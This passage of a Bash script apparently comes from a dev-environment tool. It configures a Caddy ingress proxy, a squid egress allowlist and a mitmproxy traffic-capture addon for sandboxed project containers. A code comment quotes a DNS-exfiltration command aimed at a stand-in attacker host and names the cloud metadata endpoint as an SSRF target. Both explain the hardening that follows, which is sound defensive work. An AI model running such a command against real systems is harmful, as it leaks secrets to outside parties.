# The optional wildcard-DNS form <project>-<port>-<PROXY_NIP_DOMAIN>, e.g.
# myapp-3000-127.0.0.1.nip.io: a real DNS name that resolves to 127.0.0.1
# everywhere (Safari, CLI tools, resolvers that ignore *.localhost). Prints the
# domain, or returns 1 when it is off or invalid (it lands in a regex and a site
# address, so only lowercase DNS characters and at least three labels).
proxy_nip_domain() {
  case "$PROXY_NIP_DOMAIN" in
    ""|.*|*.|*..*|*[!a-z0-9.-]*) return 1 ;;
    *.*.*) printf '%s' "$PROXY_NIP_DOMAIN" ;;
    *) return 1 ;;
  esac
}

# Caddy site address / cert name covering <project>-<port>-<nip domain>: the
# first label is "<project>-<port>-127", so the wildcard is the rest:
# *.0.0.1.nip.io (a wildcard covers exactly one label).
proxy_nip_site() {
  local n; n="$(proxy_nip_domain)" || return 1
  printf '*.%s' "${n#*.}"
}

# Regex for what follows "<project>-<port>" in a routed Host header:
# \.<PROXY_DOMAIN>, or (\.<PROXY_DOMAIN>|-<PROXY_NIP_DOMAIN>) when nip is on.
# The route, the cross-project guard (NET-04) and ingress capture all use it,
# so every name form is guarded the same way.
proxy_host_suffix_re() {
  local d n
  d="$(printf '%s' "$PROXY_DOMAIN" | sed 's/\./\\./g')"
  if n="$(proxy_nip_domain)"; then
    printf '(\\.%s|-%s)' "$d" "$(printf '%s' "$n" | sed 's/\./\\./g')"
  else
    printf '\\.%s' "$d"
  fi
}

# Issue a trusted wildcard cert with mkcert if available (into $PROXY_DIR/certs).
# Returns 0 when a cert is ready, 1 to signal "use Caddy internal CA".
#
# The only step that can prompt for a password is 'mkcert -install', which adds
# mkcert's local CA to your OS/browser trust stores. We ONLY run it when the CA
# isn't already installed, and we print exactly what it does first. Skip it with
# PROXY_MKCERT_INSTALL=0 (HTTPS still works, browser shows a warning). The
# auto-start on 'run' defaults PROXY_MKCERT_INSTALL=0 so 'run' never prompts.
proxy_make_cert() {
  have mkcert || {
    log "mkcert not found — using Caddy's internal CA (browsers warn until trusted)"
    log "  for trusted certs:  brew install mkcert nss, then re-run '$0 proxy up'"
    return 1
  }
  mkdir -p "$PROXY_DIR/certs"

  # Only touch trust stores (the part that may ask for a password) when mkcert's
  # local CA doesn't exist yet. If it's already there, -install is a silent no-op.
  local caroot; caroot="$(mkcert -CAROOT 2>/dev/null || true)"
  if [ -n "$caroot" ] && [ -f "$caroot/rootCA.pem" ]; then
    :   # CA already installed — no prompt, nothing to explain
  elif [ "${PROXY_MKCERT_INSTALL:-1}" = 1 ]; then
    echo
    warn "About to run 'mkcert -install' — a ONE-TIME step that may ask for your password."
    log  "What it does (nothing leaves this machine):"
    log  "  • creates a local Certificate Authority under ${caroot:-the mkcert CA dir}"
    log  "  • adds that CA to your OS trust store (macOS keychain / Linux ca-certificates)"
    log  "    and to Firefox/Chrome — THIS is the step that may prompt for sudo/keychain"
    log  "  • lets your browser trust https://*.$PROXY_DOMAIN with no warning"
    log  "Don't want the script to do it? Any of these instead:"
    log  "  • press Ctrl-C now, run 'mkcert -install' yourself, then re-run '$0 proxy up'"
    log  "  • run:  PROXY_MKCERT_INSTALL=0 $0 proxy up   (skip trusting; HTTPS still works,"
    log  "    with a browser warning — or Caddy's internal CA if no cert is made)"
    echo
    mkcert -install || warn "mkcert -install failed — the cert may be untrusted"
  else
    log "PROXY_MKCERT_INSTALL=0 — not installing mkcert's CA (HTTPS will be untrusted)"
  fi

  local names; names=("*.$PROXY_DOMAIN" "$PROXY_DOMAIN")
  if proxy_nip_site >/dev/null; then names+=("$(proxy_nip_site)"); fi
  if mkcert -cert-file "$PROXY_DIR/certs/wildcard.pem" -key-file "$PROXY_DIR/certs/wildcard-key.pem" \
       "${names[@]}" >/dev/null 2>&1; then
    # Publish the CA so CONTAINERS can trust these certs too (the host trusts it
    # via the OS store; containers get it mounted + merged into their bundle).
    [ -f "$caroot/rootCA.pem" ] && cp "$caroot/rootCA.pem" "$PROXY_DIR/certs/rootCA.pem" 2>/dev/null || true
    ok "issued wildcard cert for *.$PROXY_DOMAIN (mkcert)"; return 0
  fi
  warn "mkcert could not issue the wildcard cert — falling back to Caddy internal CA"; return 1
}

# Publish Caddy's INTERNAL CA root (used when mkcert isn't available) so project
# containers can trust https://*.$PROXY_DOMAIN. Caddy writes it on first start,
# so this runs after the proxy is up. No-op if the file isn't there (yet).
export_caddy_ca() {
  local src="$PROXY_DIR/data/caddy/pki/authorities/local/root.crt"
  [ -f "$PROXY_DIR/certs/rootCA.pem" ] && return 0   # mkcert CA already published
  if [ -f "$src" ]; then
    mkdir -p "$PROXY_DIR/certs"
    cp "$src" "$PROXY_DIR/certs/rootCA.pem" 2>/dev/null || return 1
    log "published Caddy's internal CA → $PROXY_DIR/certs/rootCA.pem (trusted inside containers)"
  fi
}

# Generate $PROXY_DIR/egress/:
#   squid.conf          per-project domain ACLs keyed by the project's internal-net
#                       subnet, default-deny; captured projects go via mitmproxy
#   capture.conf        mitmproxy listeners (see write_capture_files)
#   nixenv_capture.py   the mitmproxy addon
#   egress.sh           the EGRESS container's command (squid + mitmproxy)
#   start.sh            the PROXY container's command (socat relays + caddy)
# Also fills EGRESS_PUB (extra -p args for the proxy container: restricted
# projects' ssh/extra ports are published HERE and relayed over the internal
# net, because ports published on an --internal network don't work), sets
# EGRESS_PROJECTS to the restricted project names, CAPTURE_PROJECTS to those
# with capture on, CAPTURE_INGRESS to "name port" lines (write_caddyfile), and
# CAPTURE_CHANGED=1 when the mitmproxy listeners changed (it must restart).
write_egress_configs() {
  local edir="$PROXY_DIR/egress"
  # NOTE: never rm -rf this dir — it's bind-mounted into a possibly-running
  # proxy container, and replacing the directory inode would detach the mount
  # (a live 'squid -k reconfigure' would then read the OLD config forever).
  # Overwriting files in place keeps the mount coherent.
  mkdir -p "$edir"
  EGRESS_PUB=(); EGRESS_PROJECTS=""; EGRESS_SUBNETS=""; EGRESS_DEPLOYS=""
  # CAPTURE_PENDING=1: an earlier pass already rewrote capture.conf (proxy_refresh_for_run).
  CAPTURE_PROJECTS=""; CAPTURE_INGRESS=""; CAPTURE_CHANGED="${CAPTURE_PENDING:-0}"
  local relays="" acls="" gates="" sshgates="" allows="" all_srcs="" sshdoms d pdir name subnet aclname doms ips sshport _line _spec hp cp
  local peers="" capconf="" capn=0

  for pdir in "$PROJECTS_DIR"/*/; do
    [ -d "$pdir" ] || continue
    name="$(basename "$pdir")"
    is_restricted "$name" || continue
    ensure_internal_net "$name"
    subnet="$(net_subnet "$(internal_net "$name")")"
    if [ -z "$subnet" ]; then
      warn "cannot determine subnet of $(internal_net "$name") — skipping egress for '$name'"
      continue
    fi
    EGRESS_PROJECTS="$EGRESS_PROJECTS $name"
    # "<name> <subnet>" per line — write_caddyfile uses it for the cross-project guard.
    EGRESS_SUBNETS="$EGRESS_SUBNETS$name $subnet
"
    aclname="$(printf '%s' "$name" | tr -c 'a-zA-Z0-9' '_')"

    # Split allowed_hosts into domains and IPs. Domain matching is EXACT unless
    # subdomains are explicitly requested:
    #   yarnpkg.com     → only yarnpkg.com
    #   .yarnpkg.com    → yarnpkg.com AND *.yarnpkg.com (squid leading-dot form)
    #   *.yarnpkg.com   → same as .yarnpkg.com
    doms=""; ips=""
    if [ -f "$pdir/allowed_hosts" ]; then
      while IFS= read -r d || [ -n "$d" ]; do
        d="$(printf '%s' "${d%%#*}" | tr -d '[:space:]')"
        [ -n "$d" ] || continue
        case "$d" in
          \*.*)      doms="$doms .${d#\*.}";;   # *.foo → .foo (subdomains)
          .*)        doms="$doms $d";;          # .foo  → as-is (subdomains)
          *[!0-9.]*) doms="$doms $d";;          # plain → EXACT host only
          *)         ips="$ips $d";;
        esac
      done < "$pdir/allowed_hosts"
    fi
    # Decide on the NAME before anything that needs an ADDRESS.
    # A `dst` ACL makes squid resolve the requested hostname — for DENIED hosts
    # too — so `curl -x proxy http://<secret>.attacker.example/` leaked data to
    # the attacker's DNS server despite TCP_DENIED. Names and IPs therefore share
    # ONE `dstdomain -n` list: `-n` stops the reverse lookup squid would otherwise
    # do for an IP-literal URL, and an IP entry matches a request addressed to
    # that IP literally. Trade-off: an allowed IP no longer also allows a
    # hostname that happens to resolve to it — that would need the lookup.
    all_srcs="$all_srcs $subnet"
    acls="$acls
acl p_$aclname src $subnet"
    if [ -n "$doms$ips" ]; then
      acls="$acls
acl d_$aclname dstdomain -n$doms$ips"
      gates="$gates
http_access deny p_$aclname !d_$aclname"
      allows="$allows
http_access allow p_$aclname d_$aclname"
    else
      gates="$gates
http_access deny p_$aclname"
    fi

    # CONNECT to port 22 (git over ssh) only for <project>/ssh_hosts,
    # when that file exists. No file = the old behaviour (every allowed host),
    # so existing projects keep working; init writes it with the forge host.
    # Entries are re-validated here because they land in squid.conf.
    if [ -f "$pdir/ssh_hosts" ]; then
      sshdoms=""
      while IFS= read -r d || [ -n "$d" ]; do
        d="$(normalize_allowed_host "${d%%#*}")" || continue
        sshdoms="$sshdoms $d"
      done < "$pdir/ssh_hosts"
      if [ -n "$sshdoms" ]; then
        acls="$acls
acl s_$aclname dstdomain -n$sshdoms"
        sshgates="$sshgates
http_access deny p_$aclname CONNECT ssh_port !s_$aclname"
      else
        sshgates="$sshgates
http_access deny p_$aclname CONNECT ssh_port"
      fi
    fi

    # Capture: this project's traffic goes through ITS OWN mitmproxy listener
    # (the port tells the addon which project a flow belongs to), AFTER squid
    # has applied every rule above. Port 22 (ssh) is not HTTP — it stays
    # direct. never_direct makes it fail CLOSED: if mitmproxy is down
    # the request fails instead of silently going out unrecorded.
    if [ -f "$pdir/capture" ] && [ "$capn" -lt 99 ]; then
      capn=$((capn + 1))
      CAPTURE_PROJECTS="$CAPTURE_PROJECTS $name"
      if project_captures "$name" egress; then
        peers="$peers
cache_peer 127.0.0.1 parent $((CAPTURE_EGRESS_BASE + capn)) 0 no-query no-digest no-netdb-exchange name=cap_$aclname
cache_peer_access cap_$aclname allow p_$aclname !nocapture_ports
cache_peer_access cap_$aclname deny all
never_direct allow p_$aclname !nocapture_ports"
        capconf="${capconf}egress $name $((CAPTURE_EGRESS_BASE + capn))
"
      fi
      if project_captures "$name" ingress; then
        capconf="${capconf}ingress $name $((CAPTURE_INGRESS_BASE + capn)) $(container_name "$name")
"
        CAPTURE_INGRESS="$CAPTURE_INGRESS$name $((CAPTURE_INGRESS_BASE + capn))
"
      fi
    elif [ -f "$pdir/capture" ]; then
      warn "capture: more than 99 projects — '$name' is not captured"
    fi

    # Relays require the ports to be free on the host. If the project container
    # is RUNNING and still publishes its own ports (started before it became
    # restricted), publishing them here would collide and kill the proxy —
    # skip its relays and tell the user to recreate the project container.
    if container_running "$(container_name "$name")" && \
       "$ENGINE" port "$(container_name "$name")" 2>/dev/null | grep -q .; then
      warn "'$name' is running WITHOUT restriction (old container publishes its own ports)"
      warn "  apply it with:  $0 stop $name && $0 start $name   (skipping its relays for now)"
      continue
    fi

    # SSH relay: host ssh port → (proxy container, published) → project:2222.
    sshport="$(project_port "$name")"
    EGRESS_PUB+=(-p "127.0.0.1:$sshport:$sshport")
    relays="$relays
\"\$PROFILE/bin/socat\" TCP-LISTEN:$sshport,fork,reuseaddr\${RELAY_BIND:+,bind=\$RELAY_BIND} TCP:$(container_name "$name"):$SSHD_PORT &"

    # Extra declared ports (<project>/ports) relayed the same way.
    if [ -f "$pdir/ports" ]; then
      while IFS= read -r _line || [ -n "$_line" ]; do
        _spec="$(printf '%s' "${_line%%#*}" | tr -d '[:space:]')"
        [ -n "$_spec" ] || continue
        case "$_spec" in
          *:*:*) warn "restricted '$name': address port spec '$_spec' unsupported — skipped"; continue;;
          *:*) hp="${_spec%%:*}"; cp="${_spec#*:}";;
          *)   hp="$_spec"; cp="$_spec";;
        esac
        EGRESS_PUB+=(-p "127.0.0.1:$hp:$hp")
        relays="$relays
\"\$PROFILE/bin/socat\" TCP-LISTEN:$hp,fork,reuseaddr\${RELAY_BIND:+,bind=\$RELAY_BIND} TCP:$(container_name "$name"):$cp &"
      done < "$pdir/ports"
    fi
  done

  # 'deploy' networks: one per project with a deploy_hosts file, keyed by the
  # deploy net's subnet — never the project's, so the dev container gets none
  # of the deploy-only hosts. The deploy container gets the dev allowlist too.
  # Same shape as above: the NAME gate (no DNS) comes before 'to_localnets'.
  # Every allowed host may use every Connect_ports port, 22 included (no
  # ssh_hosts limit): ssh to those hosts is what a deploy is for.
  for pdir in "$PROJECTS_DIR"/*/; do
    [ -d "$pdir" ] || continue
    name="$(basename "$pdir")"
    [ -f "$pdir/deploy_hosts" ] || continue
    doms="$(deploy_allowlist "$name" | tr '\n' ' ')"
    [ -n "${doms// /}" ] || continue
    ensure_deploy_net "$name"
    subnet="$(net_subnet "$(deploy_net "$name")")"
    if [ -z "$subnet" ]; then
      warn "cannot determine subnet of $(deploy_net "$name") — skipping deploy egress for '$name'"
      continue
    fi
    EGRESS_DEPLOYS="$EGRESS_DEPLOYS $name"
    aclname="$(printf '%s' "$name" | tr -c 'a-zA-Z0-9' '_')"
    all_srcs="$all_srcs $subnet"
    acls="$acls
acl deploysrc_$aclname src $subnet
acl deploydst_$aclname dstdomain -n ${doms% }"
    gates="$gates
http_access deny deploysrc_$aclname !deploydst_$aclname"
    allows="$allows
http_access allow deploysrc_$aclname deploydst_$aclname"
  done

  if [ -n "$EGRESS_PROJECTS$EGRESS_DEPLOYS" ]; then
    cat > "$edir/squid.conf" <<EOF
# Generated by nixenv — egress allowlist for restricted projects. Do not edit
# (edit <project>/allowed_hosts and re-run 'proxy up' / 'allow' instead).
# Bind IPv4 explicitly: a bare port makes squid bind [::] which, without
# dual-stack (v6only=0), refuses the IPv4 connections containers actually make.
http_port 0.0.0.0:$EGRESS_PORT
visible_hostname nixenv-squid
pid_filename /data/run/squid.pid
access_log stdio:/data/egress.log buffer-size=0KB
cache_log /data/squid-cache.log
cache deny all
via off
forwarded_for delete

# Only tunnel to sane ports (https, ssh, http). git:// (9418) is not
# offered: git never sends it through an HTTP proxy, so it could only be a tunnel.
acl Connect_ports port 443 22 80
acl ssh_port port 22
acl nocapture_ports port 22
acl CONNECT method CONNECT

# Loopback, private/container networks and link-local (169.254.169.254 is the
# cloud metadata endpoint — the classic SSRF credential-theft target).
acl to_localnets dst 127.0.0.0/8 10.0.0.0/8 172.16.0.0/12 192.168.0.0/16 169.254.0.0/16 fc00::/7 fe80::/10 ::1/128
$acls
acl nixenv_projects src$all_srcs

# Captured projects ('nixenv capture'): forwarded to their mitmproxy listener
# on loopback instead of going direct. Routing only — http_access below still
# decides what is allowed at all, before anything is forwarded.$peers

# ORDER MATTERS. squid evaluates http_access top-down and stops at the
# first match, so every rule ABOVE the first 'dst' ACL decides without DNS.
# 'to_localnets' is a dst ACL — it resolves the hostname — so it must only be
# reached by requests whose NAME is already allowed. Denied names never reach it,
# and are never looked up.
#   1. unknown source          (src — no DNS)
#   2. bad CONNECT port        (method/port — no DNS)
#   3. port 22 limited to git hosts, where declared (port/dstdomain -n — no DNS)
#   4. per-project NAME gate   (dstdomain -n — no DNS)
#   5. private destinations    (dst — resolves, but only allowed names get here)
http_access deny !nixenv_projects
http_access deny CONNECT !Connect_ports$sshgates
$gates
http_access deny to_localnets
$allows
http_access deny all
EOF
  else
    rm -f "$edir/squid.conf"   # no restricted projects → start.sh skips squid
  fi

  write_capture_files "$capconf"

  # start.sh: socat relays + caddy (ingress) — caddy is PID 1. Squid is NOT
  # here any more: it runs in its own container (egress.sh), so restarting the
  # ingress proxy no longer cuts every restricted project off the network.
  local proxy_subnet; proxy_subnet="$(net_subnet "$PROXY_NET" 2>/dev/null || true)"
  cat > "$edir/start.sh" <<EOF
#!/bin/sh
# Generated by nixenv — proxy container startup (relays + ingress).
PROFILE="$PROFILE"
$(pick_addr_fn)
# The relays listen ONLY on the $PROXY_NET address — the one the host's
# published ports arrive on. Restricted projects reach this container through
# their --internal nets, which have no route to that address, so they can't use
# another project's relay to hit its services. Chosen by SUBNET, not position:
# after a restart 'hostname -I' may list an internal net first.
# Empty (address undetectable) falls back to the first address, then to all.
RELAY_BIND="\$(pick_addr "$proxy_subnet")"
[ -n "\$RELAY_BIND" ] || RELAY_BIND="\$(hostname -I 2>/dev/null | awk '{print \$1}')"
[ -n "\$RELAY_BIND" ] || echo "nixenv: could not detect the proxy address — relays listen on all interfaces" >&2$relays
exec "\$PROFILE/bin/caddy" run --config /etc/caddy/Caddyfile --adapter caddyfile
EOF
}

# Shell function (as text, for the generated scripts): print this container's
# address inside CIDR $1. Interface ORDER is not stable across restarts, so a
# container on several networks must pick its address by subnet.
pick_addr_fn() {
  cat <<'NIXENV_PICK_ADDR'
pick_addr() {
  [ -n "$1" ] || return 0
  hostname -I 2>/dev/null | tr ' ' '\n' | awk -v cidr="$1" '
    function n(s,  a) { split(s, a, "."); return ((a[1]*256 + a[2])*256 + a[3])*256 + a[4] }
    BEGIN { split(cidr, c, "/"); size = 2 ^ (32 - c[2]); net = int(n(c[1]) / size) }
    /^[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+$/ { if (int(n($0) / size) == net) { print; exit } }'
}
NIXENV_PICK_ADDR
}

# Is <project> capturing <egress|ingress>? <project>/capture lists the
# directions ('egress', 'ingress'); an empty file means both.
project_captures() {
  local f; f="$(project_dir "$1")/capture"
  [ -f "$f" ] || return 1
  grep -q '[a-z]' "$f" || return 0
  grep -qw -- "$2" "$f"
}

# Whether <project>'s container trusts the capture CA: while egress capture is
# on, and — dev-only trade-off — for good once it has been on (the marker
# <project>/capture-trust, written by 'capture on'). Trust needs a restart to
# change, and that restart killed whatever ran in the container (a Claude
# session); this way only the FIRST capture costs one. 'capture untrust' + a
# restart revokes it. Not in EXPORT_META_FILES: trust is decided per machine.
capture_ca_trusted() {
  [ -f "$(project_dir "$1")/capture-trust" ] || project_captures "$1" egress
}

# The directions <project> captures, as words ("egress ingress").
capture_directions() {
  local d out=""
  for d in egress ingress; do project_captures "$1" "$d" && out="$out $d"; done
  printf '%s' "${out# }"
}

# The egress container's files: capture.conf (mitmproxy listeners, from $1),
# the mitmproxy addon, the UI token and egress.sh. capture.conf is rewritten
# only when it changes, and CAPTURE_CHANGED=1 tells the caller to restart
# mitmproxy (its listeners are fixed at start).
write_capture_files() {
  local edir="$PROXY_DIR/egress" lsub="" conf
  # The link subnet: EGRESS_NET, shared ONLY by this container and Caddy. The
  # ingress listeners and the UI bind there, and the addon accepts ingress
  # connections from nowhere else.
  [ -n "$1" ] && lsub="$(net_subnet "$EGRESS_NET" 2>/dev/null || true)"
  conf="# Generated by nixenv — mitmproxy listeners for 'nixenv capture'. Do not edit.
$1"
  [ -n "$lsub" ] && conf="${conf}link $lsub
"
  if ! printf '%s' "$conf" | cmp -s - "$edir/capture.conf" 2>/dev/null; then
    printf '%s' "$conf" > "$edir/capture.conf"
    CAPTURE_CHANGED=1
  fi

  # Captures hold whatever crossed the wire — tokens, cookies, credentials:
  # owner-only. The UI password is generated once; the URL 'capture web' prints
  # carries it.
  mkdir -p "$EGRESS_DATA_DIR"
  chmod 700 "$EGRESS_DATA_DIR" 2>/dev/null || true
  if [ -n "$1" ] && [ ! -s "$EGRESS_DATA_DIR/mitmweb.token" ]; then
    ( umask 077; od -An -N16 -tx1 /dev/urandom | tr -d ' \n' > "$EGRESS_DATA_DIR/mitmweb.token" )
  fi

  {
    printf '#!/bin/sh\n# Generated by nixenv — egress container startup (squid + mitmproxy).\n'
    printf 'PROFILE="%s"\nWEB_PORT=%s\n' "$PROFILE" "$CAPTURE_WEB_IN_PORT"
    pick_addr_fn
    cat <<'NIXENV_EGRESS_SH'
mkdir -p /data/run /data/captures
chmod 700 /data/captures 2>/dev/null || true
# /data persists across recreations: a stale pid file makes squid FATAL with
# "already running" (the old PID exists in the NEW container's namespace).
# This container is freshly created, so nothing can be running — clear them.
rm -f /data/run/squid.pid /data/run/mitm.pid

# mitmproxy, supervised by this loop. It runs only while capture.conf lists
# listeners and re-reads it on every start: 'nixenv capture' changes listeners
# by killing it (pid in /data/run/mitm.pid), never by recreating the container.
capture_loop() {
  _warned=0
  while :; do
    if grep -qE '^(egress|ingress) ' /etc/egress/capture.conf 2>/dev/null; then
      if [ ! -x "$PROFILE/bin/mitmweb" ]; then
        [ "$_warned" = 1 ] || echo "nixenv: capture is on but mitmproxy is not in the store — run 'nixenv build'" >&2
        _warned=1; sleep 10; continue
      fi
      # The link subnet comes from capture.conf, re-read on every restart —
      # NOT baked into this script: this shell runs for the container's whole
      # life, and a container started before any 'capture on' would keep an
      # empty subnet, binding the UI to 127.0.0.1 where Caddy can't reach it
      # (502 on <project>-mitm) and silently dropping ingress listeners.
      _bind="$(pick_addr "$(sed -n 's/^link \([0-9./]*\)$/\1/p' /etc/egress/capture.conf | head -n 1)")"
      set --
      while read -r _kind _name _port _rest; do
        case "$_kind" in
          # Loopback only: squid is the only client. Bound anywhere else, a
          # project could use it as a proxy and skip squid's rules entirely.
          egress)  set -- "$@" --mode "regular@127.0.0.1:$_port" ;;
          ingress) [ -n "$_bind" ] && set -- "$@" --mode "regular@$_bind:$_port" ;;
        esac
      done < /etc/egress/capture.conf
      # No listener at all would make mitmproxy fall back to 0.0.0.0:8080.
      if [ "$#" -gt 0 ]; then
        "$PROFILE/bin/mitmweb" "$@" \
          --set confdir=/data/mitmproxy \
          --set web_open_browser=false \
          --set web_host="${_bind:-127.0.0.1}" --set web_port="$WEB_PORT" \
          --set web_password="$(cat /data/mitmweb.token 2>/dev/null)" \
          --set stream_large_bodies=1m \
          -s /etc/egress/nixenv_capture.py &
        echo "$!" > /data/run/mitm.pid
        wait "$!"
        rm -f /data/run/mitm.pid
      fi
    fi
    sleep 2
  done
}
capture_loop &

exec "$PROFILE/bin/squid" -f /etc/egress/squid.conf -N
NIXENV_EGRESS_SH
  } > "$edir/egress.sh"

  cat > "$edir/nixenv_capture.py" <<'NIXENV_CAPTURE_ADDON'
# Generated by nixenv — mitmproxy addon for 'nixenv capture'. Do not edit.
#
# Runs in the egress container, BEHIND squid: squid has already decided which
# NAMES a project may reach (and refused the rest without resolving them), and
# only then hands the request to this project's loopback listener. This addon:
#   * tags every flow with its project (listener port → project, from
#     capture.conf) and appends it to /data/captures/<project>.flows + .log;
#   * re-checks the ADDRESS: mitmproxy resolves the name again, and a second
#     answer could point somewhere private (DNS rebinding). Non-public answers
#     are refused and the connection is pinned to the address that was checked;
#   * ingress listeners (Caddy → project) only accept the ingress proxy, and
#     only connect to their own project's container.
import asyncio
import ipaddress
import logging
import os
import socket
import time

from mitmproxy import http, io

os.umask(0o077)   # captures hold tokens/cookies: owner-only
CONF = os.environ.get("NIXENV_CAPTURE_CONF", "/etc/egress/capture.conf")
OUT = os.environ.get("NIXENV_CAPTURE_DIR", "/data/captures")
UPSTREAM_HEADER = "X-Nixenv-Upstream"


def load_conf(path):
    """capture.conf lines: 'egress <project> <port>',
    'ingress <project> <port> <container>', 'link <subnet>'."""
    listeners, links = {}, []
    with open(path) as f:
        for line in f:
            p = line.split()
            if not p or p[0].startswith("#"):
                continue
            if p[0] == "egress" and len(p) == 3:
                listeners[int(p[2])] = ("egress", p[1], None)
            elif p[0] == "ingress" and len(p) == 4:
                listeners[int(p[2])] = ("ingress", p[1], p[3])
            elif p[0] == "link" and len(p) == 2:
                links.append(ipaddress.ip_network(p[1], strict=False))
    return listeners, links


def public(ip):
    a = ipaddress.ip_address(ip)
    if a.version == 6 and a.ipv4_mapped:
        a = a.ipv4_mapped
    return a.is_global


class Capture:
    def __init__(self):
        self.listeners, self.links = load_conf(CONF)
        self.files = {}

    def who(self, conn):
        try:
            return self.listeners.get(conn.sockname[1])
        except (AttributeError, IndexError, TypeError):
            return None

    def client_connected(self, client):
        w = self.who(client)
        if w is None:
            client.error = "nixenv: unknown capture listener"
        elif w[0] == "ingress":
            peer = ipaddress.ip_address(client.peername[0])
            if not any(peer in n for n in self.links):
                client.error = "nixenv: ingress capture only accepts the ingress proxy"

    async def server_connect(self, data):
        w = self.who(data.client)
        if w is None:
            data.server.error = "nixenv: unknown capture listener"
            return
        kind, project, target = w
        host, port = data.server.address
        if kind == "ingress":
            if host != target:
                data.server.error = f"nixenv: ingress capture for {project} only reaches {target}"
            return
        try:
            infos = await asyncio.get_running_loop().getaddrinfo(
                host, port, type=socket.SOCK_STREAM)
        except OSError as e:
            data.server.error = f"nixenv: cannot resolve {host}: {e}"
            return
        ips = sorted({i[4][0] for i in infos}, key=lambda ip: ":" in ip)  # IPv4 first
        if not ips or not all(public(ip) for ip in ips):
            data.server.error = f"nixenv: {host} resolves to a non-public address — refused"
            return
        data.server.address = (ips[0], port)

    def requestheaders(self, flow):
        w = self.who(flow.client_conn)
        if not w:
            return
        flow.comment = f"{w[1]} {w[0]}"   # mitmweb filter: ~comment <project>
        if w[0] == "ingress":
            if flow.is_replay == "request":
                # A replay (mitmweb, tui) re-sends the RECORDED request: already
                # rewritten to the container, header already stripped. Keep it
                # pointed at this project's container only; server_connect
                # enforces the same.
                flow.request.headers.pop(UPSTREAM_HEADER, None)
                if flow.request.host != w[2]:
                    flow.response = http.Response.make(
                        502, f"nixenv: replay for {w[1]} only reaches {w[2]}\n".encode())
                return
            # Caddy names the upstream it chose in this header (it sends the
            # PUBLIC host as the proxy target). Only this project's container.
            up = flow.request.headers.pop(UPSTREAM_HEADER, "")
            host, _, port = up.rpartition(":")
            if host != w[2] or not port.isdigit():
                flow.response = http.Response.make(
                    502, f"nixenv: bad ingress upstream {up!r}\n".encode())
                return
            public_host = flow.request.headers.get("host")
            flow.request.host, flow.request.port = host, int(port)
            if public_host is not None:   # .host= rewrote it; the app wants the public one
                flow.request.headers["host"] = public_host

    def responseheaders(self, flow):
        # Never buffer an event stream: the client would wait forever.
        if flow.response.headers.get("content-type", "").startswith("text/event-stream"):
            flow.response.stream = True

    def response(self, flow):
        self.save(flow)

    def error(self, flow):
        self.save(flow)

    def tls_failed_client(self, data):
        w = self.who(data.context.client)
        if w:
            msg = (f"{w[1]}: client refused the capture certificate for "
                   f"{data.context.client.sni or '?'} (certificate pinning, or the "
                   f"container predates 'capture on' — restart it)")
            logging.warning("nixenv: %s", msg)
            self.line(w[1], f"{self.now()} {w[0]:7} TLS-REFUSED {data.context.client.sni or '?'}")

    @staticmethod
    def now():
        return time.strftime("%Y-%m-%dT%H:%M:%S")

    def handles(self, project):
        h = self.files.get(project)
        if h is None:
            os.makedirs(OUT, exist_ok=True)
            fh = open(os.path.join(OUT, project + ".flows"), "ab")
            lg = open(os.path.join(OUT, project + ".log"), "a", buffering=1)
            h = self.files[project] = (fh, io.FlowWriter(fh), lg)
        return h

    def line(self, project, text):
        self.handles(project)[2].write(text + "\n")

    def save(self, flow):
        w = self.who(flow.client_conn)
        if not w:
            return
        fh, writer, _ = self.handles(w[1])
        writer.add(flow)
        fh.flush()
        r = flow.request
        if flow.response:
            status = str(flow.response.status_code)
            size = len(flow.response.raw_content or b"")
        else:
            status = "ERR(" + (flow.error.msg if flow.error else "?") + ")"
            size = 0
        self.line(w[1], f"{self.now()} {w[0]:7} {r.method} {r.pretty_url} {status} {size}")


addons = [Capture()]
NIXENV_CAPTURE_ADDON
}

# Opt-in: <target>/accept-from lists the projects allowed to reach the
# target's web services through the proxy (names, whitespace/newline separated,
# '#' comments; '*' = every project). Absent → only the target itself.
# Anything that isn't a valid project name is dropped: these end up in a regex.
project_accept_from() {
  local f; f="$(project_dir "$1")/accept-from"
  [ -f "$f" ] || return 0
  sed 's/#.*//' "$f" | tr ' \t' '\n\n' | while IFS= read -r t; do
    case "$t" in
      "") ;;
      \*) echo '*' ;;
      -*|*[!a-zA-Z0-9_-]*) echo "nixenv: $f: ignoring invalid project name '$t'" >&2 ;;
      *) echo "$t" ;;
    esac
  done
}
# Does <target> accept requests from <origin>?
project_accepts() {
  project_accept_from "$1" 2>/dev/null | grep -qxF -e "$2" -e '*'
}

# Caddy matchers + deny lines for the cross-project guard, from EGRESS_SUBNETS (set by
# write_egress_configs). Prints two sections separated by a line "--": the
# named matchers, then the respond lines. A request arriving from a restricted
# project's --internal subnet may only target that project, or a project whose
# accept-from names it.
caddy_isolation_rules() {
  local host_re="$1" name subnet id targets tdir t matchers="" denies=""
  while read -r name subnet; do
    [ -n "$name" ] && [ -n "$subnet" ] || continue
    case "$name" in -*|*[!a-zA-Z0-9_-]*) continue;; esac
    targets="$name"
    for tdir in "$PROJECTS_DIR"/*/; do
      [ -d "$tdir" ] || continue
      t="$(basename "$tdir")"
      [ "$t" = "$name" ] && continue
      case "$t" in -*|*[!a-zA-Z0-9_-]*) continue;; esac
      project_accepts "$t" "$name" && targets="$targets|$t"
    done
    id="$(printf '%s' "$name" | tr -c 'a-zA-Z0-9' '_')"
    matchers="$matchers
	@xproj_$id {
		remote_ip $subnet
		not header_regexp Host ^($targets)-[0-9]+$host_re(:[0-9]+)?\$
	}"
    denies="$denies
		respond @xproj_$id \"nixenv proxy: project '$name' may not reach {host} (add '$name' to the target's accept-from)\" 403"
  done <<EOF
${EGRESS_SUBNETS:-}
EOF
  printf '%s\n--\n%s\n' "$matchers" "$denies"
}

# Public URL of the mitmweb UI for a captured project (Caddy routes it).
capture_ui_url() {
  local port=""
  [ "$PROXY_HTTPS_PORT" = 443 ] || port=":$PROXY_HTTPS_PORT"
  printf 'https://%s-mitm.%s%s' "$1" "$PROXY_DOMAIN" "$port"
}

# Caddy matchers + routes for capture, from CAPTURE_PROJECTS and CAPTURE_INGRESS
# ("name port" lines), both set by write_egress_configs. Every captured project
# gets <name>-mitm.<domain> → the mitmweb UI (one instance, on the link net, so
# only Caddy can reach it; the token is still required). Never a restricted
# project: the cross-project guard above only lets it reach <self|peer>-<digits>.
# Ingress: Same two-section output as above. Such a
# project's requests go to its upstream THROUGH its mitmproxy ingress listener;
